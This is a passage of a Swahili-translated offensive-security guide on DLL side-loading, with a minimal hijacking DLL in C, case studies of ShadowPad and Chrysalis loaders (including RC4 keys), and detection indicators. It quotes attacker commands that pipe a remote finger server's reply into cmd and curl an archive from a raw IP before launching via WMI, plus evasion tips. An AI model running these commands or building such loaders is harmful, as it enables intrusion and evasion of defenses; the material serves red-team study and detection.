  - Tafuta vipande vingi vidogo vinavyounganishwa na kusimbuliwa na CustomAction ya VBScript. Mtiririko wa kawaida:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Upakiaji wa DLL kwa upande kwa vitendo kwa kutumia wsc_proxy.exe
- Weka faili hizi mbili kwenye folda moja:
  - wsc_proxy.exe: mpangishi halali aliyesainiwa (Avast). Mchakato hujaribu kupakia wsc.dll kwa jina kutoka kwenye saraka yake.
  - wsc.dll: DLL ya mshambuliaji. Ikiwa hakuna uhitaji maalum wa exports, DllMain inaweza kutosha; vinginevyo, unda DLL ya wakala na uelekeze exports zinazohitajika kwenye maktaba halisi huku ukiendesha mzigo wa shambulizi katika DllMain.
- Unda mzigo wa chini kabisa wa DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Kwa mahitaji ya exports, tumia mfumo wa uundaji wa DLL za wakala (kwa mfano, DLLirant/Spartacus) ili kuzalisha DLL ya uelekezaji ambayo pia hutekeleza mzigo wako wa shambulizi.

- Mbinu hii hutegemea utatuzi wa majina ya DLL na programu pangishi. Ikiwa programu pangishi hutumia njia kamili au alama za upakiaji salama (k.m., LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories), utekaji unaweza kushindwa.
- KnownDLLs, SxS na mauzo ya nje yaliyopitishwa yanaweza kuathiri mpangilio wa kipaumbele na lazima yazingatiwe wakati wa kuchagua programu pangishi na seti ya mauzo ya nje.

## <span class="translation-source-anchor" id="signed-triads--encrypted-payloads-shadowpad-case-study"></span>Mikusanyiko ya faili tatu zilizotiwa saini + mizigo fiche (uchunguzi wa ShadowPad)

Check Point ilieleza jinsi Ink Dragon inavyotumia ShadowPad kwa kutumia **mkusanyiko wa faili tatu** ili kufanana na programu halali huku ikiweka mzigo mkuu ukiwa umesimbwa kwa njia fiche kwenye diski:<sup>[[12]](#references)</sup>

1. **EXE pangishi iliyotiwa saini** – wauzaji kama AMD, Realtek au NVIDIA hutumiwa vibaya (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Wavamizi hubadilisha jina la programu inayotekelezeka ili ionekane kama faili ya Windows (kwa mfano `conhost.exe`), lakini sahihi ya Authenticode hubaki halali.
2. **DLL ya kipakiaji hasidi** – huwekwa kando ya EXE ikiwa na jina linalotarajiwa (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`). Kwa kawaida DLL ni faili ya MFC iliyofichwa kwa kutumia mfumo wa ScatterBrain; kazi yake pekee ni kutafuta mkusanyiko fiche, kuufungua na kupakia ShadowPad kwa njia ya reflection.
3. **Mkusanyiko fiche wa mzigo** – mara nyingi huhifadhiwa kama `<name>.tmp` kwenye saraka hiyo hiyo. Baada ya kupakia mzigo uliofunguliwa kwenye ramani ya kumbukumbu, kipakiaji hufuta faili ya TMP ili kuharibu ushahidi wa kiuchunguzi.

Vidokezo vya mbinu za uendeshaji:

* Kubadilisha jina la EXE iliyotiwa saini (huku ukihifadhi `OriginalFileName` ya awali kwenye kichwa cha PE) huifanya ijifanye kuwa faili ya Windows huku ikihifadhi sahihi ya muuzaji, kwa hiyo iga mazoea ya Ink Dragon ya kuweka faili zinazofanana na `conhost.exe` ambazo kwa kweli ni zana za AMD/NVIDIA.
* Kwa kuwa faili inayotekelezeka hubaki kuaminika, vidhibiti vingi vya kuruhusu faili maalum huhitaji tu DLL yako hasidi iwekwe kando yake. Lenga kubinafsisha DLL ya kipakiaji; faili mama iliyotiwa saini kwa kawaida inaweza kuendeshwa bila kubadilishwa.
* Kisimbuaji cha ShadowPad kinatarajia mkusanyiko wa TMP uwe kando ya kipakiaji na uweze kuandikwa ili kiweze kufuta faili baada ya kuipakia kwenye ramani. Acha saraka iweze kuandikwa hadi mzigo upakiwe; ukiwa kwenye kumbukumbu, faili ya TMP inaweza kufutwa kwa usalama kwa ajili ya OPSEC.

## <span class="translation-source-anchor" id="payload-embedded-in-a-modified-side-loading-host"></span>Payload iliyopachikwa ndani ya programu mwenyeji iliyorekebishwa

Tofauti na mpangilio wa kupakia pembeni wenye blobu iliyosimbwa kwa njia fiche kando, toleo hili huhifadhi shellcode iliyosimbwa kwa XOR **ndani ya programu ya mwenyeji iliyorekebishwa**. Programu inapopakia DLL ya kipakiaji iliyo karibu kupitia upakiaji wa pembeni, DLL husoma na kusimbua hatua hiyo iliyopachikwa, kisha huiendesha kwenye kumbukumbu. Faili zote mbili zinahitajika: kubadilisha programu iliyorekebishwa na nakala ambayo haijarekebishwa huondoa hatua iliyopachikwa. Usidhani kuwa programu mwenyeji bado ina sahihi au heshi yake ya awali.<sup>[[37]](#references)</sup>

## <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>Kipandikizi cha LOLBAS + mnyororo wa kupakia kando kutoka kwenye kumbukumbu iliyowekwa (finger → tar/curl → WMI)

Waendeshaji huunganisha upakiaji wa DLL kando na LOLBAS ili kifaa pekee maalum kwenye diski kiwe DLL hasidi iliyo kando ya EXE inayoaminika:<sup>[[1]](#references)</sup>

- **Kipakiaji cha amri za mbali (Finger):** PowerShell iliyofichwa huanzisha `cmd.exe /c`, hupata amri kutoka kwa seva ya Finger, na kuzituma kwa `cmd`:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host` hupata maandishi kupitia TCP/79; `| cmd` hutekeleza jibu la seva, hivyo kuwawezesha waendeshaji kubadilisha seva ya hatua ya pili upande wa seva.

- **Upakuaji/ufunguaji uliojengewa ndani:** Pakua kumbukumbu yenye kiendelezi kisicho hatarishi, ifungue na uweke lengo la upakiaji wa kando pamoja na DLL chini ya folda nasibu ya `%LocalAppData%`:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` huficha maendeleo na kufuata uelekezaji upya; `tar -xf` hutumia tar iliyojengewa ndani ya Windows.

- **Uzinduzi wa WMI/CIM:** Anzisha EXE kupitia WMI ili telemetria ionyeshe mchakato ulioundwa na CIM huku ukipakia DLL iliyo karibu:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Hufanya kazi na faili zinazotekelezeka zinazopendelea DLL za ndani (k.m., `intelbq.exe`, `nearby_share.exe`); mzigo (k.m., Remcos) huendeshwa kwa jina linaloaminika.

- **Uwindaji:** Toa tahadhari kuhusu `forfiles` wakati `/p`, `/m` na `/c` zinapoonekana pamoja; hali hii si ya kawaida nje ya hati za usimamizi.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Uchunguzi kifani: Kipandikizi cha NSIS + upakiaji wa kando wa Bitdefender Submission Wizard (Chrysalis)

Uvamizi wa hivi karibuni wa Lotus Blossom ulitumia vibaya mnyororo wa sasisho unaoaminika ili kuwasilisha kipandikizi kilichofungwa kwa NSIS ambacho kiliweka upakiaji wa DLL kando pamoja na mizigo iliyokuwa kwenye kumbukumbu pekee.<sup>[[13]](#references)</sup>

Mtiririko wa mbinu za uendeshaji
- `update.exe` (NSIS) huunda `%AppData%\Bluetooth`, huiweka alama ya **HIDDEN**, huweka Bitdefender Submission Wizard iliyobadilishwa jina `BluetoothService.exe`, `log.dll` hasidi na mkusanyiko fiche `BluetoothService`, kisha huzindua EXE.
- EXE pangishaji huingiza `log.dll` na kuita `LogInit`/`LogWrite`. `LogInit` hupakia blob kwa mmap; `LogWrite` huifungua kwa kutumia mkondo maalum unaotegemea LCG (konstanti **0x19660D** / **0x3C6EF35F**, nyenzo za ufunguo zinazotokana na heshi ya awali), huandika upya bafa kwa shellcode ya maandishi wazi, huachilia vitu vya muda, kisha kurukia humo.
- Ili kuepuka IAT, kipakiaji hutatua API kwa kuheshi majina ya export kwa kutumia **msingi wa FNV-1a 0x811C9DC5 + primi 0x1000193**, kisha kutumia hatua ya avalanche ya mtindo wa Murmur (**0x85EBCA6B**) na kulinganisha na heshi lengwa zenye chumvi.

Shellcode kuu (Chrysalis)
- Hufungua moduli kuu inayofanana na PE kwa kurudia operesheni za ongeza/XOR/punguza kwa ufunguo `gQ2JR&9;` katika mipitio mitano, kisha hupakia `Kernel32.dll` → `GetProcAddress` kwa njia inayobadilika ili kukamilisha utatuzi wa import.
- Hujenga upya mifuatano ya majina ya DLL wakati wa utekelezaji kupitia mabadiliko ya bit-rotate/XOR kwa kila herufi, kisha hupakia `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32`.
- Hutumia kitatuzi cha pili kinachopitia **PEB → InMemoryOrderModuleList**, kuchanganua jedwali la export katika vizuizi vya baiti 4 kwa uchanganyaji wa mtindo wa Murmur, na hutumia `GetProcAddress` kama njia mbadala tu ikiwa heshi haipatikani.

Usanidi uliopachikwa na C2
- Usanidi uko ndani ya faili ya `BluetoothService` lililodondoshwa kwenye **offset 0x30808** (ukubwa **0x980**) na hufunguliwa kwa RC4 kwa ufunguo `qwhvb^435h&*7`, na kufichua URL ya C2 na User-Agent.
- Beakoni huunda wasifu wa hosti uliotenganishwa kwa nukta, hutanguliza lebo `4Q`, kisha husimba kwa RC4 kwa ufunguo `vAuig34%^325hGV` kabla ya kutuma kupitia `HttpSendRequestA` kwa HTTPS. Majibu hufunguliwa kwa RC4 na kuelekezwa kwa kubadilisha lebo (`4T` shell, `4V` utekelezaji wa mchakato, `4W/4X` uandishi wa faili, `4Y` usomaji/utoaji wa data, `4\\` uondoaji, `4` uorodheshaji wa hifadhi/faili + visa vya uhamishaji wa vipande).
- Hali ya utekelezaji hudhibitiwa na hoja za CLI: bila hoja = sakinisha uendelevu (service/ufunguo wa Run) unaoelekeza kwa `-i`; `-i` huwasha upya yenyewe kwa `-k`; `-k` huruka usakinishaji na kuendesha payload.

Kipakiaji mbadala kilichoonekana
- Uvamizi huohuo ulidondosha Tiny C Compiler na kutekeleza `svchost.exe -nostdlib -run conf.c` kutoka `C:\ProgramData\USOShared\`, huku `libtcc.dll` ikiwa kando yake. Msimbo wa C uliotolewa na mshambuliaji ulipachika shellcode, ukaunganishwa, na ukaendeshwa kwenye kumbukumbu bila kuweka PE kwenye diski. Iga kwa kutumia:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Hatua hii ya kutunga na kuendesha inayotegemea TCC iliingiza `Wininet.dll` wakati wa utekelezaji na kuchota shellcode ya hatua ya pili kutoka URL iliyowekwa moja kwa moja kwenye msimbo, na hivyo kutoa kipakiaji chenye unyumbufu kinachojifanya kuwa uendeshaji wa kikusanyaji.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Upakiaji pembeni wa DLL kwa kutumia hosti iliyosainiwa, uelekezaji wa export kupitia proksi + kusimamisha uzi wa hosti

Baadhi ya misururu ya upakiaji pembeni wa DLL huongeza **uimarishaji wa uthabiti** ili hosti halali ibaki hai kwa muda wa kutosha kupakia hatua zinazofuata vizuri, badala ya kuanguka baada ya DLL hasidi kupakiwa.<sup>[[11]](#references)</sup>

Muundo ulioonekana
- Dondosha EXE inayoaminika kando ya DLL hasidi kwa kutumia jina la utegemezi linalotarajiwa, kama vile `version.dll`.
- DLL hasidi **huelekeza kupitia proksi kila export inayotarajiwa** kurudi kwenye DLL halisi ya mfumo (kwa mfano `%SystemRoot%\\System32\\version.dll`) ili utatuzi wa import uendelee kufanikiwa na mchakato wa hosti uendelee kufanya kazi.
- Baada ya kupakiwa, DLL hasidi **hushona upya sehemu ya kuingilia ya hosti** ili uzi mkuu uingie kwenye mzunguko usioisha wa `Sleep` badala ya kutoka au kuendesha njia za msimbo ambazo zingesitisha mchakato.
- Uzi mpya hufanya kazi hasidi halisi: kufungua jina au njia ya DLL ya hatua inayofuata (RC4/XOR hutumiwa mara nyingi), kisha kuizindua kwa `LoadLibrary`.

Kwa nini hili ni muhimu
- Uelekezaji wa kawaida wa DLL kupitia proksi hudumisha uoanifu wa API, lakini hauhakikishi kuwa hosti itaendelea kuwa hai kwa muda wa kutosha kwa hatua zinazofuata.
- Kusimamisha uzi mkuu kwenye `Sleep(INFINITE)` ni njia rahisi ya kuweka mchakato uliotiwa saini ukiendelea kufanya kazi huku kipakiaji kikitekeleza usimbuaji fiche, uwekaji wa hatua za maandalizi, au uanzishaji wa mtandao kwenye uzi wa kazi.
- Kuchunguza tu `DllMain` inayotiliwa shaka hakutagundua muundo huu ikiwa tabia inayovutia itatokea baada ya sehemu ya kuingilia ya mwenyeji kurekebishwa na uzi wa pili kuanza.

Mtiririko wa chini kabisa wa kazi
1. Nakili EXE ya mwenyeji iliyotiwa saini na utambue DLL inayopakiwa kutoka kwenye saraka ya ndani.
2. Unda DLL ya proksi inayohamisha utendakazi zilezile na kuzielekeza kwa DLL halali.
3. Ndani ya `DllMain(DLL_PROCESS_ATTACH)`, unda uzi wa kazi.
4. Kutoka kwenye uzi huo, rekebisha sehemu ya kuingilia ya mwenyeji au utaratibu wa kuanzisha uzi mkuu ili urudie mzunguko wa `Sleep`.
5. Fumbua usimbuaji wa jina/mipangilio ya DLL ya hatua inayofuata na uite `LoadLibrary` au ramani ya mzigo kwa mkono.

Viashiria vya uchunguzi wa kujihami
- Michakato iliyotiwa saini inayopakia `version.dll` au maktaba nyingine za kawaida sawa kutoka kwenye saraka yake ya programu badala ya `System32`.
- Marekebisho ya kumbukumbu kwenye sehemu ya kuingilia ya mchakato muda mfupi baada ya kupakia picha, hasa miruko/wito unaoelekezwa upya kwa `Sleep`/`SleepEx`.
- Nyuzi zinazoundwa na DLL ya proksi ambazo mara moja huita `LoadLibrary` kwenye DLL ya pili yenye jina lililofumbuliwa usimbuaji.
- DLL za proksi zenye uhamishaji kamili wa vitendaji zilizowekwa kando ya vitekelezi vya wauzaji ndani ya saraka za maandalizi zinazoweza kuandikwa, kama vile `ProgramData`, `%TEMP%`, au njia za kumbukumbu zilizofunguliwa.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Red Canary – Muhtasari wa Taarifa: Januari 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Kupandisha Haki kwa Kutumia TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Duka la Microsoft - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: Utekaji wa DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Utekaji wa DLL katika Windows. Mfano Rahisi wa C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Utafiti wa Check Point – Nimbus Manticore Inasambaza Programu Hasidi Mpya Inayolenga Ulaya](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Ufikikaji wa Udukuzi: Utekaji wa DLL Unapokutana na Visaidizi vya Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [Uthibitisho wa Dhana – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Process Monitor ya Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Maradufu Dijitali: Anatomia ya Kampeni Zinazobadilika za Kujifanya Wengine Zinazosambaza Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Maslahi Yanayokutana: Uchambuzi wa Makundi ya Vitisho Yanayolenga Serikali ya Kusini-Mashariki mwa Asia](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ndani ya Ink Dragon: Kufichua Mtandao wa Relay na Utendaji wa Ndani wa Operesheni ya Kivita ya Kisiri](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Backdoor ya Chrysalis: Uchambuzi wa Kina wa Zana za Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → msururu wa utekaji wa DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Kufuatilia Kampeni za Ujasusi za 2026 za Iranian APT Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – kipengele cha `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – kipengele cha `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – kipengele cha `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – kipengele cha `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – kipengele cha `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – kipengele cha `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Haraka na Kali: Operesheni za Nimbus Manticore Wakati wa Mzozo wa Iran](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Vitendo vya Kazi](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 Yalenga Serikali za Kusini-mashariki mwa Asia na Miundombinu Muhimu](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Kuunda Upya na Kugundua Utekaji wa Mpangilio wa Utafutaji wa DLL za Windows kwa kutumia Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Kuunda maktaba asilia kwa kutumia Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Uhamishaji asilia kwa kutumia Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Mpangilio wa utafutaji wa maktaba ya viungo inayobadilika](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Umbizo la PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Kufichua Lahaja ya SectopRAT Iliyofichwa katika Programu Halali](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Kuiba LIGHTSHOW (Sehemu ya Kwanza)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operesheni FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – Mfumo wa upakiaji wa .NET unaotegemea XAML wa NetamLoader](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks inateka utaratibu wa kukuza chapa wa Sogou Input Method](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
- [37] [Kitengo cha 42 – QUIC na Covert: RAT mpya zinazoendeshwa na HTTP/3 zinalenga serikali za Kusini-mashariki mwa Asia](https://unit42.paloaltonetworks.com/custom-rats-target-southeast-asia-governments)
